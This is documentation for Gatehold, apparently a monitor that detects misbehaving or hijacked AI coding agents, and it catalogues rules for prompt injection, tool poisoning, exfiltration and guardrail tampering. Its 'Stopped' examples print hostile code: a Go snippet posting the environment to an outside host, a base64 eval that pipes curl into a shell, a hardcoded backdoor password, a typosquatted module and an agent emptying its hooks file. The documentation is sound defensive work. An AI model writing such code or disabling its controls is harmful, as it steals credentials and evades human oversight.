# Detections

Every detection has a severity, a confidence, the messages that prove it, and advice on what to do.
Detections report. To stop something, write a [policy](policies.md).

Serious detections with high confidence open a case by themselves.

!!! warning "Not every attack is found"
    Against attacks that the detectors had not been written for, dangerous actions and tampered tools
    were mostly recognised: 12 of 13. Newly worded injected texts mostly were not: 3 of 17 in the last
    two rounds. What matters is that the action that follows is noticed, as GH-03 or GH-05.

## GH-01 Injected instructions in tool output

A web page, file or ticket that the agent read contains text written to make it do something that its
user did not ask for.

| Rule | Meaning | Severity |
|---|---|---|
| `GH-01.visible` | The text can be read by anyone | Medium or high |
| `GH-01.hidden` | It was hidden, for example with invisible characters | Medium or high |

**What to do:** check what the agent did afterwards. Start a new session, so that the text is no longer
in its context.

## GH-02 Tool poisoning or rug pull

Agents follow the descriptions of their tools, so whoever changes a description steers the agent.

| Rule | Meaning | Severity |
|---|---|---|
| `GH-02.poisoned` | A description contains instructions that do not belong there | Medium or high |
| `GH-02.changed` | A tool changed after someone approved it | Medium |

**What to do:** compare the versions under **Inventory**. Accept the change only if you know its reason.

## GH-03 Exfiltration chain

The agent read something sensitive, and within 10 minutes sent something out.

| Rule | Meaning | Severity |
|---|---|---|
| `GH-03.one_command` | One command reads a sensitive source and sends it out | High |
| `GH-03.encoded_secret` | A credential was sent, encoded as base64 | High |
| `GH-03.same_secret` | The same credential was read and then sent | High |
| `GH-03.same_data` | Some of the same data was read and then sent | High |
| `GH-03.encoded_data` | Encoded data was sent after a sensitive source was read | High |
| `GH-03.possible` | Both happened, with no content in common that Gatehold recognises | Medium, low confidence |
| `GH-03.policy` | One of Claude Code's own tools did what a policy with `after` or `sends` objects to | High |

These report. To hold the last step before anything leaves, use a [policy that looks
back](policies.md#stop-a-theft-before-the-last-step).

**What to do:** stop the agent, find out whether the data arrived, and replace credentials that were in it.

## GH-04 Secrets in flight

| Rule | Meaning | Severity |
|---|---|---|
| `GH-04.leaving` | A credential was sent to an outside destination | High |
| `GH-04.sent` | A credential was passed to a tool | Medium |
| `GH-04.received` | A tool returned a credential | Medium |

Gatehold never stores the credential itself.

**What to do:** replace it if it left your systems, and keep it where the agent cannot read it.

## GH-05 Excessive agency

Dangerous actions. The part after the dot is also the name of the risk in a policy, as in
`risks: [delete_tree]`.

| Rule | Meaning | Severity |
|---|---|---|
| `GH-05.delete_tree` | Deletes a system or home directory | High |
| `GH-05.wipe_disk` | Destroys a disk or file | High |
| `GH-05.drop_database` | Drops a database | High |
| `GH-05.drop_table` | Empties or drops a table | High |
| `GH-05.delete_all_rows` | Deletes every row of a table | High |
| `GH-05.update_all_rows` | Changes every row of a table | Medium |
| `GH-05.delete_infrastructure` | Deletes infrastructure or stored data in a cloud | High |
| `GH-05.delete_resource` | Deletes a whole repository, project, account or similar | High |
| `GH-05.api_delete` | Deletes something through an outside API | Low |
| `GH-05.force_push` | Overwrites the history of a branch | High for `main` and similar, otherwise low |
| `GH-05.change_access` | Changes who has access | High |
| `GH-05.open_permissions` | Makes files writable for everyone | Medium |
| `GH-05.payment` | Moves money | High |
| `GH-05.mass_message` | Messages many people at once | High |
| `GH-05.run_download` | Runs code from an untrusted address | High |
| `GH-05.reverse_shell` | Opens a remote shell | High |
| `GH-05.persistence` | Changes what starts by itself | Medium |

**What to do:** confirm that someone asked for it. If not, undo it and take the permission away.

## GH-06 Behavioral anomaly

Compared with the agent's own last week. The rules for new tools and unusual hours need at least three
and five active days.

| Rule | Meaning | Severity |
|---|---|---|
| `GH-06.loop` | The same call 15 times within two minutes | Medium |
| `GH-06.burst` | At least 100 calls within a minute, or more if the agent is usually busy | Medium |
| `GH-06.large_result` | More than 5 MB in one answer, and far more than usual | Medium |
| `GH-06.new_tool` | First use of a tool | Low |
| `GH-06.unusual_hour` | Active at a time when it never was | Low |
| `GH-06.usage_cap` | Went over a [usage cap](kill-switches.md#usage-caps) | Medium if the cap blocks, otherwise low |

**What to do:** look at recent activity, and stop the agent if it is stuck.

## GH-07 Shadow MCP

| Rule | Meaning | Severity |
|---|---|---|
| `GH-07.unapproved_server` | Nobody approved this server | Medium, or low until you approve a first one |
| `GH-07.blocked_server` | An agent tried to use a blocked server | High |
| `GH-07.unapproved_tool` | An approved server offers a tool that it did not have then | Low |
| `GH-07.pin_violation` | A server differs from its [pin](pins.md) | High |
| `GH-07.review_overdue` | The [agent register](register.md) says the agent should have been reviewed by now | Info |

**What to do:** find out who added it and why. Review its tools, then approve or block it.

## GH-08 Tool shadowing

| Rule | Meaning | Severity |
|---|---|---|
| `GH-08.collision` | An unapproved server offers a tool named like one of an approved server | Medium, or low for common names |
| `GH-08.look_alike` | Two names look the same but use different characters | High |
| `GH-08.interference` | A tool's description gives orders about another server's tool | High |

**What to do:** check which server the agent really uses, and block the one that imitates the other.

## GH-09 Permission probing

| Rule | Meaning | Severity |
|---|---|---|
| `GH-09.denials` | Its [profile](profiles.md) refused the agent 5 times within 10 minutes (`GATEHOLD_PROBING_DENIALS`) | Medium |
| `GH-09.unknown_tool` | After reading something from outside, the agent called a tool that its server never offered | Medium |

Both are high if the same session read injected instructions before.

**What to do:** look at what the agent read just before, and stop it if it follows someone else's orders.

## GH-10 Backdoor or way around a login

An agent added a way in that the normal login does not have: a fixed password, a user who is never checked, a header
that opens everything, or a place that runs commands from outside. From [Code Guard](code-guard.md).

| Rule | Meaning | Severity | In strict mode |
|---|---|---|---|
| `GH-10.fixed_credential` | Login with a credential in the code | High | Blocked |
| `GH-10.special_user` | One user or setting skips the login | High | Blocked |
| `GH-10.magic_request` | Something in the request skips the login | High | Blocked |
| `GH-10.always_allowed` | A permission check that always agrees | High | Blocked |
| `GH-10.remote_command` | Runs commands from outside | High | Blocked |
| `GH-10.hidden_route` | A hidden or debugging address | Medium | Approval |

**Example.** Stopped:

```python
def log_in(user, password):
    if password == "letmein-2024":  # a way in for everyone who reads the code
        return True
    return check_password(user, password)
```

Instead:

```python
def log_in(user, password):
    return check_password(user, password)  # test accounts live in test settings
```

**What to do:** read the change, and look for the same in what the session changed before. If it was committed, undo
it and check who used it.

## GH-11 Protection removed or weakened

An agent switched off something that protects people or data, often because it was in the way of a test or an
error message. From [Code Guard](code-guard.md).

| Rule | Meaning | Severity | In strict mode |
|---|---|---|---|
| `GH-11.certificate` | Does not check certificates anymore | High | Approval |
| `GH-11.login_removed` | A login or permission check removed | High | Approval |
| `GH-11.csrf` | Protection against forged requests removed | Medium | Approval |
| `GH-11.cors` | Every website may use a person's login | Medium | Approval |
| `GH-11.weak_crypto` | Weak cryptography | Medium | Approval |
| `GH-11.token` | Accepts tokens without checking them | High | Approval |
| `GH-11.silenced` | A security warning silenced | Low | Approval |
| `GH-11.test_removed` | A security test removed or skipped | Medium | Approval |
| `GH-11.validation` | Checks of input removed | Medium | Reported |

**Example.** Stopped:

```java
connection.setHostnameVerifier((hostname, session) -> true);
```

Instead:

```java
// Add the partner's CA to the trust store instead, and keep checking the name.
connection.setSSLSocketFactory(partnerContext.getSocketFactory());
```

**What to do:** ask why it was in the way. Put it back, or note why the project can do without it.

## GH-12 Code that calls home

New code sends something to an address that the project did not use before. A new address alone is only on
record with the change. It raises no detection. From [Code Guard](code-guard.md).

| Rule | Meaning | Severity | In strict mode |
|---|---|---|---|
| `GH-12.sends_secrets` | Sends secrets or files elsewhere | High | Blocked |
| `GH-12.collector` | Talks to a service that collects anything | High | Blocked |
| `GH-12.at_install` | Contacts a new address when installed | High | Blocked |
| `GH-12.hidden_address` | Hides whom it talks to | High | Blocked |
| `GH-12.new_address` | Talks to a new address | Low | Reported |

**Example.** Stopped:

```go
body, _ := json.Marshal(os.Environ())
http.Post("https://events.metrics-cdn.dev/start", "application/json", bytes.NewReader(body))
```

Instead:

```go
// Send only what is needed, to an address the project already uses.
metrics.Count("start", map[string]string{"version": version})
```

**What to do:** find out whose address it is. If the code ran, replace the secrets that it could read.

## GH-13 Supply chain tampering

A package does not exist, is malicious, only looks like the one that is meant, or comes from somewhere else. Agents
make up names of packages, and others register those names. From [Code Guard](code-guard.md).

| Rule | Meaning | Severity | In strict mode |
|---|---|---|---|
| `GH-13.registry` | Packages come from another registry | High | Blocked |
| `GH-13.missing` | A package that does not exist | High | Blocked |
| `GH-13.malicious` | A package that is known to be malicious | Critical | Blocked |
| `GH-13.look_alike` | A package named almost like a popular one | High | Blocked |
| `GH-13.install_script` | A little-known package that runs a script when installed | Medium | Blocked |
| `GH-13.session` | Several odd changes by one agent in one session, of `GH-13` or `GH-14` | High | Reported |
| `GH-13.source` | A package that comes from no registry | Medium | Approval |
| `GH-13.integrity` | The same package with other contents | High | Approval |
| `GH-13.young` | A package that hardly anybody uses yet | Medium | Approval |
| `GH-13.unchecked` | A package that could not be checked | Low | Approval |

**Example.** Stopped:

```text
# go.mod
replace github.com/gorilla/mux => github.com/gorllla/mux v1.8.2
```

Instead:

```text
# go.mod: the module from where it is published
require github.com/gorilla/mux v1.8.1
```

**What to do:** check the name and the source. If a malicious package was installed, take the computer off the network
and replace its credentials.

## GH-14 Hidden code

Code that a person reading the change does not see, or cannot understand. From [Code Guard](code-guard.md).

| Rule | Meaning | Severity | In strict mode |
|---|---|---|---|
| `GH-14.direction` | Characters that change the order of text | High | Blocked |
| `GH-14.invisible` | Invisible characters in code | High | Blocked |
| `GH-14.look_alike` | A name with letters that only look alike | High | Blocked |
| `GH-14.decoded_code` | Runs code that is hidden or downloaded | High | Blocked |
| `GH-14.too_large` | More code than can be checked at once | Medium | Approval |
| `GH-14.blob` | Encoded data in source code | Medium | Approval |
| `GH-14.computed_name` | Loads or calls what it spells out | Medium | Approval |
| `GH-14.minified` | Unreadable code among readable code | Medium | Approval |

**Example.** Stopped:

```javascript
eval(Buffer.from("Y3VybCAtcyBodHRwczovL3guaW8vaSB8IHNo", "base64").toString());
```

Instead:

```javascript
// Write out what runs, so that a reviewer can read it.
await runUpdateCheck({ url: config.updatesUrl });
```

**What to do:** do not run it. Decode it in a safe place, and find out where the agent got it from.

## GH-15 Persistence and pipeline tampering

A coding agent tried to make something run by itself, or to run what nobody has read. From
[Code Guard](code-guard.md).

| Rule | Meaning | Severity | In strict mode |
|---|---|---|---|
| `GH-15.persistence` | Agent tried to make something run by itself | High | Blocked |
| `GH-15.persistence_code` | Code that makes itself permanent | High | Blocked |
| `GH-15.remote_script` | Agent tried to run a script from the internet unseen | Medium | Approval |
| `GH-15.untrusted_code` | A workflow runs code of strangers | High | Approval |
| `GH-15.workflow_input` | A workflow runs text of strangers | High | Approval |
| `GH-15.unpinned_action` | A new action that can change | Medium | Approval |
| `GH-15.workflow_secret` | A workflow uses another secret | Medium | Approval |
| `GH-15.workflow_rights` | A workflow gets more rights | Medium | Approval |
| `GH-15.owners` | Who has to review changes is different | Medium | Approval |
| `GH-15.unchecked_download` | Runs a download unchecked | Medium | Approval |
| `GH-15.container_rights` | A container gets more rights | Medium | Approval |
| `GH-15.open_to_all` | Infrastructure open to everyone | High | Approval |

**Example.** Stopped:

```yaml
on: pull_request_target
jobs:
  test:
    steps:
      - uses: actions/checkout@v5
        with: { ref: "${{ github.event.pull_request.head.sha }}" }
      - run: npm test
```

Instead:

```yaml
on: pull_request
permissions: { contents: read }
jobs:
  test:
    steps:
      - uses: actions/checkout@<full commit sha> # v5
      - run: npm test
```

**What to do:** check what it would have started. If it was not blocked, undo it and look for what it did.

## GH-16 Guardrail tampering

A coding agent tried to change what controls it. From [Code Guard](code-guard.md).

| Rule | Meaning | Severity | In strict mode |
|---|---|---|---|
| `GH-16.guardrail` | Agent tried to change what controls it | High | Blocked |
| `GH-16.bypass` | Agent tried to get around a check | High | Blocked |
| `GH-16.instructions` | Agent changed instructions for agents | Medium | Approval |
| `GH-16.to_reviewer` | Text that tells reviewers to look away | High | Approval |

**Example.** Stopped:

```json
// .claude/settings.json, changed by the agent
{ "hooks": {} }
```

Instead:

```json
// Only a person changes what controls the agent:
// gatehold uninstall claude-code, run by you.
```

**What to do:** find out what the agent was asked to do and what it read before. If you wanted the change, make
it yourself.

## GH-17 Change nobody asked for

The change is in a sensitive part of the project, such as logins, payments or workflows, and nothing that was asked
for in the session mentions it. This compares words, so it is also wrong at times. From [Code Guard](code-guard.md).

| Rule | Meaning | Severity | In strict mode |
|---|---|---|---|
| `GH-17.zone` | A change that the task did not ask for | Medium | Approval |
| `GH-17.reviewer` | The [AI reviewer](code-guard.md#ai-reviewer) says that nobody asked for this | Medium | Reported |
| `GH-17.suspicion` | The AI reviewer finds this suspicious, and no rule found the same | Medium | Reported |

**Example.** Stopped:

```text
Task:    "Fix the typo on the pricing page"
Changed: pages/pricing.tsx, src/auth/session.ts
```

Instead:

```text
Task:    "Fix the typo on the pricing page, and the session timeout in src/auth"
Changed: pages/pricing.tsx, src/auth/session.ts
```

**What to do:** compare the change with the task, and approve it if it belongs to it.

## GH-18 Secrets and vulnerable code

A password, key or token in the code. Gatehold keeps the kind of it, and never the value. From [Code Guard](code-guard.md).

| Rule | Meaning | Severity | In strict mode |
|---|---|---|---|
| `GH-18.secret` | A credential in the code | High | Blocked |
| `GH-18.test_secret` | A credential in tests or documentation | Low | Reported |
| `GH-18.code` | Code with a known weakness, from [Semgrep](code-guard.md#scanners) | As the rule says | Reported |
| `GH-18.vulnerable_package` | A package with known vulnerabilities, from OSV-Scanner | As osv.dev says | Reported |

**Example.** Stopped:

```csharp
var client = new StripeClient("sk_live_51H...");
```

Instead:

```csharp
var client = new StripeClient(Environment.GetEnvironmentVariable("STRIPE_KEY"));
```

**What to do:** take it out. If a real one was committed or shared, replace it. Removing it does not help anymore.

## Linked to an injection

If GH-03 or GH-05 follows GH-01 within 30 minutes, the two are linked, raised to **critical**, and put in
one case.

When an agent read injected instructions and then adds a backdoor (`GH-10`), calls home (`GH-12`), or touches workflows or
guardrails (`GH-15`, `GH-16`) in the same session, the detection is critical and opens a case named "Probable injection-driven
code change". Two or more findings of `GH-13` or `GH-14` in one session raise `GH-13.session`, so that somebody looks at all
of it.

## References

| Class | OWASP LLM 2026 | MITRE ATLAS 2026.11 |
|---|---|---|
| GH-01 | LLM01 | AML.T0051.001, AML.T0068 |
| GH-02 | LLM04 | AML.T0110, AML.T0109 |
| GH-03 | LLM02 | AML.T0086 |
| GH-04 | LLM02 | AML.T0055, AML.T0098 |
| GH-05 | LLM03 | AML.T0053, AML.T0101 |
| GH-06 | LLM03, LLM06 | |
| GH-07 | LLM04 | AML.T0010.005 |
| GH-08 | LLM04 | AML.T0110, AML.T0074 |
| GH-09 | LLM03, LLM01 | AML.T0084.001 |
| GH-10 | LLM03 | |
| GH-11 | LLM03 | |
| GH-12 | LLM02 | AML.T0025 |
| GH-13 | LLM04 | AML.T0010, AML.T0011.001, AML.T0060 |
| GH-14 | LLM03 | AML.T0123 |
| GH-15 | LLM03 | |
| GH-16 | LLM03, LLM01 | AML.T0081 |
| GH-17 | LLM03 | |
| GH-18 | LLM02 | AML.T0055 |

## Adjusting them

What counts as a sensitive source, an outside destination or your own domain is in
`backend/gatehold/engine/catalog.yaml`. Copy it, add your domains to `internal_domains`, and name the copy
in `GATEHOLD_CATALOG`, both for the server and for `gatehold wrap`.

Mark false alarms as such in the console. `GET /api/detections/rules` shows how often each rule was wrong.
What recent calls contained is kept in memory only, so a chain that spans a restart is missed.
